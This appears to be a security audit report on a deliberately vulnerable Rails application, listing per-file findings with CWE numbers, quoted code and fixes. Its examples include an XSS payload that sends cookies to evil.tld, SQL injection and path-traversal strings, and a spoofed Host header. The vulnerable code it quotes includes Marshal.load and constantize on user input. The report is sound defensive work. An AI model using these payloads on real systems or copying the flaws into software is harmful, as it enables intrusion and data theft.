
## Dockerfile

### [MEDIUM] Container image runs as root (no USER directive)
- **File**: `Dockerfile:9`
- **CWE**: CWE-250
- **Evidence**:
```
FROM --platform=linux/amd64 ruby:3.4.1
RUN apt-get update -qq && apt-get install -y build-essential libpq-dev nodejs
RUN mkdir /myapp
WORKDIR /myapp
ADD Gemfile /myapp/Gemfile
ADD Gemfile.lock /myapp/Gemfile.lock
RUN gem install bundler
RUN bundle install
ADD . /myapp
```
- **Explanation**: The Dockerfile never switches to a non-root account (`USER` is absent), so the application and every process it spawns execute with UID 0 inside the container. Any code-execution path in the Ruby app (template injection, unsafe deserialization, a dependency RCE) immediately yields root privileges inside the container, which is the first step of a container escape (e.g. writing to `/proc/sys`, overwriting kernel modules, or abusing a privileged/host-mounted volume). Combined with the fact that `build-essential` and the full toolchain remain in the final image (no multi-stage build), an attacker also gets compilers and `nodejs` available for post-exploitation. Remediation: add `RUN groupadd -r app && useradd -r -g app app`, `COPY --chown=app:app ...`, and `USER app` before `CMD`.

### [MEDIUM] Whole build context copied into the image, risking secret exposure
- **File**: `Dockerfile:9`
- **CWE**: CWE-538
- **Evidence**:
```
ADD . /myapp
```
- **Explanation**: `ADD . /myapp` copies the entire Docker build context into the image. Unless a `.dockerignore` exists, this includes `.git/` (full repository history and any credentials accidentally committed), `.env`/`.env.production` files with API keys and database passwords, `config/master.key` or `config/credentials.yml.enc` plus `config/credentials.yml.key`, SSH keys (`~/.ssh`), and local `log/`/`tmp/` files. These secrets are then baked into an image layer that is pushed to a registry, readable by anyone with pull access and recoverable via `docker history`/layer extraction even if later deleted by a subsequent `RUN rm`. The `ADD` instruction also preserves the original file ownership/permissions. Remediation: add a `.dockerignore` excluding `.git`, `.env*`, `config/master.key`, `*.pem`, `log/`, `tmp/`, and copy only the required application files explicitly.

## app/controllers/admin_controller.rb

### [CRITICAL] Broken access control: administrative authorization skipped for `admin_id == "1"`
- **File**: `app/controllers/admin_controller.rb:3`
- **CWE**: CWE-863 (Incorrect Authorization) / CWE-284 (Improper Access Control)
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def admin_param
  params[:admin_id] != "1"
end
```
- **Explanation**: The `administrative` authorization filter is only executed when `params[:admin_id] != "1"`. Consequently, every action that operates on the record with id `1` (the super-admin account) is reachable by **any authenticated user** — no admin role is required. Concretely, a low-privileged user can send `POST /admin/update_user?admin_id=1` with `user[password]=attacker` (or `user[email]`, `user[admin]=true`, etc.) and overwrite the super-admin's credentials, then log in as the administrator → full privilege escalation / complete account takeover. The same bypass applies to `delete_user` (`admin_id=1` → `user.destroy` on the super-admin, a destructive DoS) and to `get_user` (explicitly excluded via `except: [:get_user]`, so any user can read any user's admin flag). The guard must be inverted: authorization must be enforced for *all* admin actions regardless of the target id, and the target user must be checked for admin privileges.

### [HIGH] Mass assignment via `to_unsafe_h` allows arbitrary attribute (e.g. `admin` role) overwrite
- **File**: `app/controllers/admin_controller.rb:39`
- **CWE**: CWE-915 (Improperly Controlled Modification of Dynamically-Determined Object Attributes)
- **Evidence**:
```ruby
user_params = params[:user].to_unsafe_h if params[:user].respond_to?(:to_unsafe_h)
user_params ||= params[:user]
...
filtered_params = user_params.reject { |k, v| (k == "password" || k == "password_confirmation") && v.blank? }
user.update(filtered_params)
user.save!
```
- **Explanation**: `to_unsafe_h` deliberately strips Rails' strong-parameter protection, so every key the client sends is written straight onto the model. The only filtering performed is for blank password fields. An attacker who reaches this action can inject `user[admin]=true` (privilege escalation to administrator), `user[confirmed]=true`, `user[reset_password_token]=...`, `user[role]=admin`, or any other column the `User` model exposes. Combined with the authorization bypass above, this is reachable by an ordinary authenticated user against the `admin_id=1` record, allowing takeover of the super-admin account. The action must use explicit strong parameters (`params.require(:user).permit(...)`) and must never permit role/flag columns such as `admin`.

### [MEDIUM] User-controlled column names passed into an analytics query (SQL injection surface)
- **File**: `app/controllers/admin_controller.rb:13`
- **CWE**: CWE-89 (SQL Injection)
- **Evidence**:
```ruby
fields = custom_fields.join(",")
...
@analytics = Analytics.hits_by_ip(params[:ip], fields)
...
def custom_fields
  params.require(:field).keys
end
```
- **Explanation**: The list of selected columns is taken verbatim from the request body (`params[:field].keys`) and handed to `Analytics.hits_by_ip` as a raw field list. If that method interpolates the field list into a `SELECT ...` clause (the typical implementation of such a helper), the attacker fully controls the projection and can inject SQL fragments, e.g. `field[1) UNION SELECT password,email FROM users--]=x`, turning a read-only report into arbitrary data extraction (password hashes, tokens) or, with stacked/malicious expressions, data modification. The field names must be validated against an allow-list of real column names (or the query must use a static projection / bound identifiers) before being used.

### [LOW] IDOR: any authenticated user can read arbitrary users' admin status
- **File**: `app/controllers/admin_controller.rb:27`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key) / CWE-200
- **Evidence**:
```ruby
before_action :administrative, if: :admin_param, except: [:get_user]
...
def get_user
  @user = User.find_by_id(params[:admin_id].to_s)
  arr = ["true", "false"]
  @admin_select = @user.admin ? arr : arr.reverse
end
```
- **Explanation**: `get_user` is explicitly excluded from the `administrative` filter, so any logged-in (non-admin) user can request any `admin_id` and learn whether that account is an administrator, enabling targeted privilege-escalation attempts against the identified admin account (and enumerating valid user ids via the `nil`/`NoMethodError` behaviour). The action should be protected by the same admin authorization as the other user-management actions.

## app/controllers/api/v1/mobile_controller.rb

## Security Review — `app/controllers/api/v1/mobile_controller.rb`

### [CRITICAL] Unrestricted dynamic class resolution from user input (`constantize`)
- **File**: `app/controllers/api/v1/mobile_controller.rb:10` (also `:17`)
- **CWE**: CWE-470 (Use of Externally-Controlled Input to Select Classes or Code)
- **Evidence**:
```ruby
def show
  if params[:class]
    model = params[:class].classify.constantize
    respond_with model.find(params[:id]).to_json
  end
end

def index
  if params[:class]
    model = params[:class].classify.constantize
    respond_with model.all.to_json
  else
    respond_with nil.to_json
  end
end
```
- **Explanation**: `params[:class]` is fully attacker-controlled and is passed straight into `.classify.constantize` with no allow-list, no whitelist of permitted models, and no authorization check. An attacker can resolve **any** constant loaded in the application (e.g. `?class=User`, `?class=Admin::User`, `?class=ActiveRecord::InternalMetadata`, `?class=ActionController::Base`, `?class=ActiveJob::Base`…). Once resolved, the controller invokes `.find(params[:id])` / `.all` on it and serializes the result with `to_json`. This gives an unauthenticated attacker:
  * **Full table dumps of every ActiveRecord model in the app** (`index` → `model.all.to_json`), including `users`, `admin_users`, `sessions`, `api_keys`, `oauth_access_tokens`, `password_reset_tokens`, etc. — leaking password hashes, session tokens and secrets.
  * **Arbitrary single-record read** for any model and any primary key (`show`).
  * **Arbitrary object instantiation side effects**: `constantize` triggers autoloading of arbitrary files, and calling `.all`/`.find` on non-ActiveRecord constants can execute arbitrary code paths in their class-level `method_missing`/`find` implementations (e.g. `Gem::Specification`, `ActiveSupport::Deprecation` subclasses), and `to_json` on arbitrary objects can invoke `as_json`/`read_attribute` overrides with side effects. In practice this is a well-known Rails RCE/data-exfiltration primitive.
  * **Denial of service**: `model.all` on a huge table (e.g. `?class=AuditLog`) loads the entire table into memory and serializes it.
  The fix is to map a small set of permitted identifiers to an explicit constant (e.g. `ALLOWED = { 'users' => User }.freeze` and `model = ALLOWED[params[:class]]; return head :not_found unless model`).

### [HIGH] Authentication disabled on the endpoint (broken access control)
- **File**: `app/controllers/api/v1/mobile_controller.rb:3`
- **CWE**: CWE-306 (Missing Authentication for Critical Function)
- **Evidence**:
```ruby
class Api::V1::MobileController < ApplicationController
  skip_before_action :authenticated
  before_action :mobile_request?
```
- **Explanation**: `skip_before_action :authenticated` removes the authentication filter for the entire controller, so `show` and `index` are reachable by anonymous, unauthenticated clients. Combined with the class-resolution flaw above, this turns the endpoint into an anonymous database dump of the whole schema. The `mobile_request?` filter does **not** mitigate this: in Rails 5+ a `before_action` that returns `false` does not halt the callback chain (it only renders/redirects if it explicitly does so), so a request with a non-mobile User-Agent simply continues into the action. There is also no authorization check on the resolved model, so even an authenticated low-privilege user can read tables they should never see.

### [MEDIUM] Insecure Direct Object Reference on arbitrary records
- **File**: `app/controllers/api/v1/mobile_controller.rb:11`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```ruby
respond_with model.find(params[:id]).to_json
```
- **Explanation**: The record is looked up by a client-supplied primary key with no ownership/tenant scoping (no `current_user.records.find(params[:id])`, no `policy`/`authorize` call). Any user — or an unauthenticated attacker, given `skip_before_action :authenticated` — can enumerate `id` values and read any row of any model, e.g. `GET /api/v1/mobile?class=User&id=1`, `?class=AdminUser&id=1`, exposing e-mail addresses, roles and profile data. Additionally, `params[:id]` is passed unvalidated into `find`, allowing non-integer keys to raise unhandled exceptions (error/DoS) and, on models with composite or string primary keys, further unintended lookups.

## app/controllers/application_controller.rb

### [HIGH] CSRF protection explicitly disabled
- **File**: `app/controllers/application_controller.rb:9`
- **CWE**: CWE-352
- **Evidence**:
```ruby
  # Our security guy keep talking about sea-surfing, cool story bro.
  # Prevent CSRF attacks by raising an exception.
  # For APIs, you may want to use :null_session instead.
  #protect_from_forgery with: :exception
```
- **Explanation**: The `protect_from_forgery` call that Rails generates in `ApplicationController` has been commented out, so no CSRF token is validated for any state-changing request (account/profile updates, time-off requests, admin actions). The controller authenticates via `session[:user_id]` and `cookies[:auth_token]`, both of which are automatically attached by the browser, so a malicious site can craft an auto-submitting form/JS request that performs actions as the logged-in victim (e.g. changing work info, approving leave, or admin operations). Enabling `protect_from_forgery with: :exception` (or `:null_session` for API endpoints) restores the token check.

### [MEDIUM] `sanitize_font` helper performs no sanitization (CSS/XSS injection)
- **File**: `app/controllers/application_controller.rb:58`
- **CWE**: CWE-79
- **Evidence**:
```ruby
  def sanitize_font(css)
    css
  end
```
- **Explanation**: The method is explicitly exposed to the view layer via `helper_method :current_user, :is_admin?, :sanitize_font` and its name promises sanitization of user-supplied font/CSS values, yet it returns the input verbatim. Any template that interpolates user-controlled data through this helper (e.g. `style="font-family: <%= sanitize_font(@user.font) %>"`) will emit attacker-controlled CSS. Because CSS values can break out of the attribute/property context (`"; background:url(javascript:...)`, or `</style><script>...` when inlined into a `<style>` block), this allows CSS injection and, depending on the rendering context, stored XSS. The helper must actually strip/escape quotes, angle brackets, `url()`, `expression()`, and `javascript:` sequences, or the value should be allow-listed to a safe font list.

### [MEDIUM] Host-header poisoning of generated mailer URLs
- **File**: `app/controllers/application_controller.rb:13`
- **CWE**: CWE-644
- **Evidence**:
```ruby
  def mailer_options
    ActionMailer::Base.default_url_options[:protocol] = request.protocol
    ActionMailer::Base.default_url_options[:host]     = request.host_with_port
  end
```
- **Explanation**: The mailer's URL base is taken directly from the client-supplied `Host`/`X-Forwarded-Host` header without validation against a configured trusted host list. An attacker sends a request with `Host: evil.com` (or a spoofed forwarded host) and triggers an email (password reset, notification, invite). The resulting email contains links pointing to `http://evil.com/...`, so the victim authenticates on the attacker's site — credential/phishing compromise. The host should be taken from a fixed configuration value (e.g. `Rails.application.config.action_mailer.default_url_options`) and the app should enforce `config.hosts` to reject unknown Host headers.

## app/controllers/benefit_forms_controller.rb

### [CRITICAL] Unsafe reflection on user-controlled `params[:type]` allows arbitrary class instantiation
- **File**: `app/controllers/benefit_forms_controller.rb:12`
- **CWE**: CWE-470
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: `params[:type]` is fully attacker-controlled and is passed straight into `constantize`, which resolves *any* constant in the application/Rails/Ruby load path and then calls `.new(path)` on it with an attacker-controlled argument. There is no allow-list of permitted classes. This is the classic "unsafe reflection" gadget: depending on the classes loaded in the process, an attacker can instantiate objects whose constructors perform dangerous side effects (e.g. `Net::HTTP.new(host, port)` for SSRF, `Gem::SpecFetcher`, `ActiveRecord`/`ActiveSupport` classes that open files or connections, or any class whose initializer shells out / evaluates input), and the returned object is then handed to `send_file`, which may call `to_path`/`to_s` on it. At minimum this is an arbitrary-object-instantiation primitive; in a Rails app with a rich constant namespace it is frequently escalatable to remote code execution. The bare `rescue` only hides errors and does not constrain the input.

### [HIGH] Path traversal in `download` enables arbitrary file disclosure
- **File**: `app/controllers/benefit_forms_controller.rb:11-13`
- **CWE**: CWE-22
- **Evidence**:
```ruby
path = params[:name]
file = params[:type].constantize.new(path)
send_file file, disposition: "attachment"
```
- **Explanation**: `params[:name]` is used verbatim as the file path that is ultimately streamed to the client by `send_file`. No sanitization, no `File.basename`, no confinement to the upload directory is performed. An authenticated attacker can request `?type=<AllowedClass>&name=../../../../etc/passwd` (or `.../config/database.yml`, `.../config/master.key`, `.../config/credentials.yml.enc`, `.env`, private keys) and the server will return the contents of that file as a download. Combined with the `constantize` primitive above, the attacker can even choose a class whose constructor accepts a raw path so the traversal is passed through unmodified. Result: disclosure of secrets, credentials and source code, leading to full account takeover.

### [HIGH] Missing authorization check on file download (IDOR / broken access control)
- **File**: `app/controllers/benefit_forms_controller.rb:9-17`
- **CWE**: CWE-862
- **Evidence**:
```ruby
def download
  begin
    path = params[:name]
    file = params[:type].constantize.new(path)
    send_file file, disposition: "attachment"
  rescue
    redirect_to user_benefit_forms_path(user_id: current_user.id)
  end
end
```
- **Explanation**: The `download` action never references `current_user` and never verifies that the requested file belongs to the requesting user, nor that the user is entitled to that benefit form. Any authenticated user (and, depending on the route filter, possibly any user) can enumerate and download other users' uploaded benefit documents by guessing/iterating the `name` parameter, and the uploaded documents are stored in `public/data` (see below) where they are also reachable without authentication. Sensitive PII/benefit documents are therefore exposed to unauthorized parties.

### [MEDIUM] Uploaded documents stored under `public/` and served directly by the web server
- **File**: `app/controllers/benefit_forms_controller.rb:70-71`
- **CWE**: CWE-552
- **Evidence**:
```ruby
data_path = Rails.root.join("public", "data")
@uploaded_files = Dir.glob("#{data_path}/*").reject { |f| File.directory?(f) || File.basename(f) == '.gitkeep' }.map do |file|
```
- **Explanation**: The upload flow writes user-supplied files into `public/data`, a directory that is served statically by the web server (or by the front-end web server in production). Files placed there bypass the application's authentication and authorization layer entirely, so the documents are retrievable by unauthenticated users via a direct URL such as `/data/<original_filename>`. This defeats the access control that the `download` action is supposed to enforce and exposes users' uploaded benefit documents (PII) publicly. The listing also exposes the exact on-disk filenames to any authenticated user, which makes the traversal/download abuse above trivial to target.

### [MEDIUM] Upload validation relies solely on filename extension
- **File**: `app/controllers/benefit_forms_controller.rb:36-45`
- **CWE**: CWE-434
- **Evidence**:
```ruby
allowed_extensions = %w[.pdf .doc .docx .jpg .jpeg .png]
file_extension = File.extname(file.original_filename).downcase

unless allowed_extensions.include?(file_extension)
```
- **Explanation**: The only server-side validation of the uploaded file is the client-supplied filename extension; the MIME type and the actual file magic bytes are never checked. Because the file is then written into the web-served `public/data` directory, an attacker can upload a file whose content is HTML/JavaScript or an SVG-like payload while naming it `x.pdf` (or `x.jpg`), and depending on the static file server's content-type sniffing the payload may be rendered/executed in the site's origin. Additionally, filenames are taken from the client, so names containing traversal sequences or shell metacharacters are carried into the storage path. Extension-only checks should be complemented by content-type/magic-byte validation, filename sanitization, and storage outside the publicly served root.

## app/controllers/password_resets_controller.rb

### [CRITICAL] Insecure Deserialization via `Marshal.load` on user-supplied parameter
- **File**: `app/controllers/password_resets_controller.rb:6`
- **CWE**: CWE-502
- **Evidence**:
```ruby
user = Marshal.load(Base64.decode64(params[:user])) unless params[:user].nil?
```
- **Explanation**: The `params[:user]` request parameter is Base64-decoded and passed straight into `Marshal.load`, which is a known RCE primitive. An attacker submits a Base64-encoded Ruby Marshal payload (e.g. using a `ERB`/`Gem::Requirement`/`ActiveSupport::MessageVerifier`/`Gem::Installer` gadget chain from the app's loaded gems) as `user`, and the server instantiates attacker-controlled objects during deserialization, leading to arbitrary code execution as the application user. Even without a working gadget chain, the attacker fully controls the object graph: they can marshal a `User` instance with `admin: true`, `role: "admin"`, or any other attribute, and it is persisted by `user.save!` on line 10 — a full privilege-escalation / mass-assignment bypass. The value must never be deserialized from client input; the reset flow should look the user up server-side by an opaque, signed token.

### [HIGH] Reflected XSS through `html_safe` on attacker-controlled email parameter
- **File**: `app/controllers/password_resets_controller.rb:36`
- **CWE**: CWE-79
- **Evidence**:
```ruby
flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
```
- **Explanation**: `params[:email]` is interpolated into a string and then marked `html_safe`, which disables Rails' automatic HTML escaping. An attacker crafts a link such as `.../password_resets/send_forgot_password?email=<script>document.location='https://evil.tld/?c='+document.cookie</script>`, and the payload is echoed verbatim into the flash message rendered on the next page, executing JavaScript in the victim's browser. This enables session/token theft, CSRF-token exfiltration, and phishing of the reset flow. The `.html_safe` call must be removed (or the value escaped) — note the success branch on line 33 is safe only by accident.

### [HIGH] Password reset token is fully predictable and forgeable (no secret, no randomness, no expiry)
- **File**: `app/controllers/password_resets_controller.rb:47`
- **CWE**: CWE-330 / CWE-640
- **Evidence**:
```ruby
def generate_token(id, email)
  hash = Digest::MD5.hexdigest(email)
  "#{id}-#{hash}"
end
```
- **Explanation**: The reset token is composed solely of the user id and the unsalted MD5 of the user's email address — both of which are known to (or guessable by) the attacker. Anyone can compute `Digest::MD5.hexdigest("victim@example.com")` offline and request `.../password_resets/confirm_token?token=1-<md5>`. `is_valid?` (lines 52–62) only re-computes the same MD5 and compares, so the forged token is accepted, the attacker then submits a new password for the victim account (via the marshaled `params[:user]`), and takes over the account. Tokens must be generated with a cryptographically secure random value (`SecureRandom.urlsafe_base64`) stored server-side with an expiry, and compared with a constant-time comparison.

### [HIGH] Password reset token validation lacks expiry, is unanchored, and crashes on unknown user
- **File**: `app/controllers/password_resets_controller.rb:52`
- **CWE**: CWE-613 / CWE-20
- **Evidence**:
```ruby
def is_valid?(token)
  if token =~ /(?<user>\d+)-(?<email_hash>[A-Z0-9]{32})/i
    @user = User.find_by(id: $~[:user])
    email = Digest::MD5.hexdigest(@user.email)
    return true if email == $~[:email_hash]
  end
end
```
- **Explanation**: The token has no timestamp and no single-use/revocation tracking, so a leaked or intercepted reset link remains valid forever — even after the user has already reset their password. The regex is not anchored (`\A...\z`), so any string containing a valid-looking `id-hash` substring is accepted, allowing trivial token smuggling. Additionally, `User.find_by(id: ...)` may return `nil` for a non-existent id, causing `NoMethodError` on `@user.email` — an unhandled 500 that can be used to enumerate valid user ids (valid ids proceed to render the reset form, invalid ids raise). The comparison also uses `==` on a hex digest rather than a constant-time comparison.

### [LOW] User enumeration through differing password-reset responses
- **File**: `app/controllers/password_resets_controller.rb:30`
- **CWE**: CWE-203
- **Evidence**:
```ruby
@user = User.find_by_email(params[:email]) unless params[:email].nil?

if @user && password_reset_mailer(@user)
  flash[:success] = "Password reset email sent to #{params[:email]}"
  redirect_to :login
else
  flash[:error] = "There was an issue sending password reset email to #{params[:email]}".html_safe unless params[:email].nil?
end
```
- **Explanation**: The response distinguishes between registered and unregistered email addresses (success message + redirect vs. error message), allowing an attacker to enumerate valid accounts by observing the flash/redirect behavior. The flow should always return the same generic message and status regardless of whether the address exists.

## app/controllers/pay_controller.rb

### [HIGH] Insecure Direct Object Reference in Pay deletion (IDOR)
- **File**: `app/controllers/pay_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```ruby
def destroy
  pay = Pay.find_by_id(params[:id])
  if pay.present? and pay.destroy
    flash[:success] = "Successfully Deleted Entry"
  else
    flash[:error] = "Unable to process that request at this time"
  end
  redirect_to user_pay_index_path
end
```
- **Explanation**: The record is looked up by a globally unique `params[:id]` with no ownership check against `current_user` (contrast with `update_dd_info`/`show`, which correctly scope to `current_user`). Any authenticated user can enumerate sequential/UUID `id` values and issue `DELETE /pay/:id` for another user's payment setup, destroying their bank account/routing details and direct-deposit configuration. This is a broken access control flaw leading to unauthorized modification/deletion of other users' financial records (and denial of service for those users).

### [MEDIUM] Unauthenticated-ciphertext decryption oracle for bank account data
- **File**: `app/controllers/pay_controller.rb:38`
- **CWE**: CWE-311
- **Evidence**:
```ruby
def decrypted_bank_acct_num
  decrypted = Encryption.decrypt_sensitive_value(params[:value_to_decrypt])
  respond_to do |format|
    format.json { render json: {account_num: decrypted || "No Data" } }
  end
end
```
- **Explanation**: This endpoint accepts an arbitrary attacker-supplied ciphertext and returns its plaintext. It is a generic decryption oracle: any ciphertext the attacker can obtain (their own stored `bank_account_num`, a value leaked through logs, exports, backups, or a shared/known ciphertext) can be replayed here to recover the plaintext bank account number. If the encryption scheme is not authenticated (e.g. deterministic AES without a MAC, or a fixed/static IV), the oracle additionally enables bit-flipping/padding-oracle style attacks and offline brute-forcing of key material. The endpoint should never accept client-supplied ciphertext for decryption; decryption must be performed server-side only on values the server itself retrieved and owns, with an ownership check against `current_user`.

## app/controllers/sessions_controller.rb

### [HIGH] Open redirect via unvalidated `params[:url]` after login
- **File**: `app/controllers/sessions_controller.rb:12` (used at `:26`)
- **CWE**: CWE-601
- **Evidence**:
```ruby
def create
  path = params[:url].present? ? params[:url] : home_dashboard_index_path
  ...
  if user
    ...
    redirect_to path
```
- **Explanation**: `params[:url]` is fully attacker-controlled and is passed straight to `redirect_to` with no host validation (no `URI` parsing, no allow-list of internal paths, no `allow_other_host: false` enforcement). A crafted link such as `https://app.example.com/login?url=https://evil.example/login` authenticates the victim and then bounces them to the attacker's site, which can host a convincing phishing clone of the dashboard and harvest the freshly issued session/`auth_token`. The same tainted value is also echoed in the `new` action (`@url = params[:url]`), enabling the redirect to be chained through the real login page. Impact: credential/session phishing and loss of user trust in the legitimate domain.

### [MEDIUM] Session fixation — session id is not regenerated on authentication
- **File**: `app/controllers/sessions_controller.rb:24`
- **CWE**: CWE-384
- **Explanation**:
```ruby
if params[:remember_me]
  cookies.permanent[:auth_token] = user.auth_token
else
  session[:user_id] = user.id
end
```
- **Explanation**: On successful authentication the pre-login session identifier is reused and merely populated with `user.id`; `reset_session` is never called (it is only used in `destroy`). An attacker who can plant a known session id in the victim's browser (e.g. via a subdomain cookie injection, a URL-based session parameter, or XSS on a related host) keeps that same session id after the victim logs in, and the attacker's pre-authenticated session becomes the victim's authenticated session — full account takeover. Regenerating the session id (`reset_session` before assigning `session[:user_id]`) is required.

### [MEDIUM] Long-lived authentication cookie issued without `secure`/`httponly`/`same_site` hardening
- **File**: `app/controllers/sessions_controller.rb:22`
- **CWE**: CWE-614
- **Evidence**:
```ruby
cookies.permanent[:auth_token] = user.auth_token
```
- **Explanation**: The "remember me" cookie is written with `cookies.permanent` (≈20-year lifetime) and no explicit `secure: true`, `same_site: :lax`/`strict`, or short `expires`. Unless the application sets these globally (not shown), the bearer `auth_token` is transmitted over plain HTTP (sniffable on any network path), and is sent on cross-site requests, widening the exposure of a full account token. The token is also stored as a raw, static, non-rotating value, so any leak (log, backup, XSS) grants indefinite access with no revocation path.

### [MEDIUM] No rate limiting or lockout on the login endpoint
- **File**: `app/controllers/sessions_controller.rb:11-30`
- **CWE**: CWE-307
- **Explanation**:
```ruby
def create
  path = params[:url].present? ? params[:url] : home_dashboard_index_path
  begin
    user = User.authenticate(params[:email].to_s.strip.downcase, params[:password])
  rescue RuntimeError => e
```
- **Explanation**: `create` performs an unauthenticated, unlimited number of password guesses with no throttling, CAPTCHA, or account lockout, and no generic delay. Combined with the fact that the failure path returns distinguishable behaviour (see the error-message finding below), this permits high-speed credential stuffing and password brute-forcing against known e-mail addresses.

### [LOW] Internal exception message disclosed to the user / nil dereference on failed login
- **File**: `app/controllers/sessions_controller.rb:16-29`
- **CWE**: CWE-209
- **Evidence**:
```ruby
rescue RuntimeError => e
  # don't do ANYTHING
end

if user
  ...
else
  flash[:error] = e.message
  render "sessions/new"
end
```
- **Explanation**: The rescued `RuntimeError` message (which may contain internal details such as SQL fragments, model state, or stack context raised by `User.authenticate`) is copied verbatim into `flash[:error]` and rendered back to the anonymous user, leaking implementation information and helping an attacker tune credential-stuffing attacks. In addition, when no exception is raised (the normal "wrong password" case) `e` is `nil`, so `e.message` raises `NoMethodError` and the login attempt returns a 500 error instead of a clean failure — an availability/UX defect that also produces noisy error logs. The failure branch should set a fixed generic message (e.g. "Invalid email or password") and never surface raw exception text.

## app/controllers/tutorials_controller.rb

### [HIGH] ReDoS via nested quantifiers in unauthenticated username validation endpoint
- **File**: `app/controllers/tutorials_controller.rb:57`
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```ruby
username_pattern = /^(a+)+$/
...
is_valid = username =~ username_pattern
```
- **Explanation**: The controller skips authentication (`skip_before_action :authenticated`, line 4), so `params[:username]` is fully attacker-controlled and unauthenticated. The pattern `^(a+)+$` contains the classic nested-quantifier ambiguity: for an input such as `"aaaaaaaaaaaaaaaaaaaaaaaaaaaaaa!"` the engine must try every possible partition of the run of `a`s before failing, which is exponential in the length of the string. A single request with ~30–40 characters can consume an unbounded amount of CPU (until `Regexp.timeout` fires, if configured at all — otherwise the worker thread hangs indefinitely and the process can be tied up permanently). Because the endpoint is publicly reachable and each request burns a full regex-timeout window (1s by default in Rails 8), an attacker can saturate the app server / Puma worker pool with a handful of concurrent requests, causing denial of service for the whole application. The `rescue Regexp::TimeoutError` block only converts the hang into a slow 400 response — it does not prevent the resource exhaustion.

### [HIGH] ReDoS via nested quantifiers in unauthenticated email validation endpoint
- **File**: `app/controllers/tutorials_controller.rb:23`
- **CWE**: CWE-1333 (Inefficient Regular Expression Complexity)
- **Evidence**:
```ruby
email_pattern = /^([a-zA-Z0-9_\-\.]+)@((\[[0-9]{1,3}\.[0-9]{1,3}\.[0-9]{1,3}\.)|(([a-zA-Z0-9\-]+\.)+))([a-zA-Z]{2,4}|[0-9]{1,3})(\]?)$/
...
is_valid = email =~ email_pattern
```
- **Explanation**: Same issue on an unauthenticated endpoint (`skip_before_action :authenticated`). The domain portion `(([a-zA-Z0-9\-]+\.)+)` nests a `+` quantifier inside another `+` quantifier, so a string of dot-separated labels (e.g. `a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a.a!@`) has exponentially many ways to be partitioned between the inner and outer quantifiers. Matching such input causes catastrophic backtracking, pinning a server thread for the full `Regexp.timeout` window (or forever if `Regexp.timeout` is unset/disabled in the deployment). Repeated concurrent calls to `/tutorials/redos_email` exhaust the request-handling capacity of the app, producing a denial-of-service condition. The timeout rescue merely reports the elapsed time after the CPU has already been consumed.

## app/controllers/users_controller.rb

### [CRITICAL] SQL Injection via string interpolation in user lookup
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-89
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]
```
- **Explanation**: The attacker-controlled value `params[:user][:id]` is interpolated directly into a raw SQL string. A request such as `PUT /users/update` with `user[id]=' OR '1'='1` (or a UNION-based payload such as `user[id]=0' UNION SELECT password FROM users--`) breaks out of the quoted literal and executes arbitrary SQL against the database. This allows reading arbitrary tables (password hashes, tokens, personal data), and depending on the DBMS/driver, writing or deleting rows, or executing stacked statements. The result is full database compromise. The fix is to use `User.find_by(id: params[:user][:id])` with a sanitized/cast value.

### [HIGH] Mass assignment (`permit!`) allows privilege escalation at signup
- **File**: `app/controllers/users_controller.rb:50`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params
  params.require(:user).permit!
end
```
- **Explanation**: `permit!` whitelists every parameter, including model attributes that should never be user-controlled, such as `admin`, `role`, `admin`/`is_admin` flags, `confirmed`, `password_digest`, or `id`. The `create` action is unauthenticated (`skip_before_action :authenticated, only: [:new, :create]`), so an anonymous attacker can POST to the signup endpoint with `user[admin]=true` (or `user[role]=admin`) and create an account with administrative privileges, taking full control of the application. Strong parameters must explicitly whitelist only the intended attributes (e.g. `permit(:email, :password, :password_confirmation, :first_name, :last_name)`).

### [HIGH] Broken access control / IDOR: any user's record can be modified
- **File**: `app/controllers/users_controller.rb:29`
- **CWE**: CWE-639
- **Evidence**:
```ruby
user = User.where("id = '#{params[:user][:id]}'")[0]

if user
  user.update(user_params_without_password)
```
- **Explanation**: The `update` action never verifies that the target `params[:user][:id]` corresponds to `current_user` (there is no `authorize`/`current_user == user` check). Any authenticated user can submit a request with another user's ID and modify that user's `email`, `first_name`, `last_name` and `admin` flag, or change their password (lines 33-35 set `user.password` from request params and call `user.save!`). This yields horizontal and vertical privilege escalation: an attacker can hijack another account by setting a known password, or promote themselves to admin by setting `admin` on their own record.

### [HIGH] Unprivileged attribute `admin` explicitly permitted in account update
- **File**: `app/controllers/users_controller.rb:55`
- **CWE**: CWE-915
- **Evidence**:
```ruby
def user_params_without_password
  params.require(:user).permit(:email, :admin, :first_name, :last_name)
end
```
- **Explanation**: Even though the comment claims "unpermitted attributes are ignored in production", the whitelist explicitly includes `:admin`, a privilege-bearing attribute. A regular user can POST `user[admin]=true` to the update endpoint and self-promote to administrator, gaining access to all administrative functionality and data. Authorization flags must never be mass-assignable; they should be set only by trusted server-side code.

### [LOW] Password comparison using `==` (non-constant-time)
- **File**: `app/controllers/users_controller.rb:33`
- **CWE**: CWE-208
- **Evidence**:
```ruby
if params[:user][:password].present? && (params[:user][:password] == params[:user][:password_confirmation])
```
- **Explanation**: Ruby string `==` short-circuits on the first differing byte, so the comparison time leaks information about the expected value. In this specific case the impact is limited (it compares two attacker-supplied values), but the pattern of comparing secrets with `==` is unsafe and should use `ActiveSupport::SecurityUtils.secure_compare` for constant-time comparison.

## app/controllers/work_info_controller.rb

### [MEDIUM] Missing authorization check allows any user to view another user's work info (IDOR)
- **File**: `app/controllers/work_info_controller.rb:4`
- **CWE**: CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```ruby
def index
  @user = User.find_by(id: params[:user_id])
  if !(@user) || @user.admin
    flash[:error] = "Sorry, no user with that user id exists"
    redirect_to home_dashboard_index_path
  end
end
```
